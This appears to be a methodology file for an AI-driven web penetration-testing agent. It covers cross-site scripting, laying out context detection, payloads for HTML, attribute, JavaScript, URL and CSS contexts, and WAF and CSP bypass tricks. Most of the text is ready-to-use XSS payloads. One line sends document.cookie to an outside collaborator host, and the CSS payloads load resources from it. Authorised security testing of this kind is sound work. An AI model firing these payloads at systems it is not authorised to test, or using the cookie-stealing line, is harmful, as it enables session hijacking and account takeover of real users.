# XSS Testing

Test for Cross-Site Scripting across all reflection contexts.

## Context Detection

First, identify the reflection context by injecting a unique marker:
```
test1234< >"'&
```
Use `get_proxy_http_history_regex` to find reflection. Then classify context:

### Context 1: HTML Body
Reflected inside `<div>...</div>`, `<p>...</p>`, `<span>...</span>`

Primary payloads:
```html
<script>alert(document.domain)</script>
<script>fetch('http://{collaborator}/?c='+document.cookie)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<body onload=alert(document.domain)>
```

### Context 2: HTML Attribute
Reflected inside `<input value="HERE">`, `<div data-x="HERE">`

Test payloads:
```html
" onmouseover="alert(document.domain)
" autofocus onfocus="alert(document.domain)
" onclick="alert(document.domain)
' onmouseover='alert(document.domain)
` onmouseover=`alert(document.domain)
```

If `<>` are blocked:
```html
" onmouseover=alert(document.domain) x="
```

### Context 3: JavaScript String
Reflected inside `<script>var x = 'HERE';</script>`

Test payloads:
```javascript
'-alert(document.domain)-'
';alert(document.domain)//
</script><script>alert(document.domain)</script>
\'-alert(document.domain)//
```

### Context 4: JavaScript Template Literal
Reflected inside `` `HERE` ``

Test payloads:
```javascript
${alert(document.domain)}
```

### Context 5: URL / HREF
Reflected in `<a href="HERE">`, `<iframe src="HERE">`

Test payloads:
```
javascript:alert(document.domain)
data:text/html,<script>alert(document.domain)</script>
```

### Context 6: CSS
Reflected in `<style>`, `style=` attribute

Test (IE/Edge legacy):
```css
@import url(http://collaborator/)
expression(alert(document.domain))
-moz-binding(url(http://collaborator/xss.xml))
```

## Bypass Techniques

### WAF Bypass
Try if `<script>` is blocked:
```html
<scr<script>ipt>alert(1)</scr</script>ipt>
<ScRiPt>alert(1)</ScRiPt>
<svg><script>alert&#40;1&#41;</script>
<img src=x onerror=&#97;lert(1)>
<details open ontoggle=alert(1)>
```

### Event Handler Alternatives
```html
<svg onload=alert(1)>
<marquee onstart=alert(1)>
<video onplay=alert(1)>
<audio oncanplay=alert(1)>
<object data=javascript:alert(1)>
```

### CSP Bypass
If CSP blocks inline scripts:
- Check for `script-src 'unsafe-inline'`
- Check for JSONP endpoints: `<script src="/api/jsonp?callback=alert(1)">`
- DOM clobbering: `<form id=submit><input name=action value=javascript:alert(1)>`

## DOM XSS Detection
Search history for dangerous sinks via `get_proxy_http_history_regex`:
```
eval\(
innerHTML
document\.write
location\.hash
location\.search
\.src
setTimeout\(
setInterval\(
```

For DOM XSS, trace the data flow from source (URL parameter, `location.hash`, `postMessage`) to sink — don't just inject HTML.
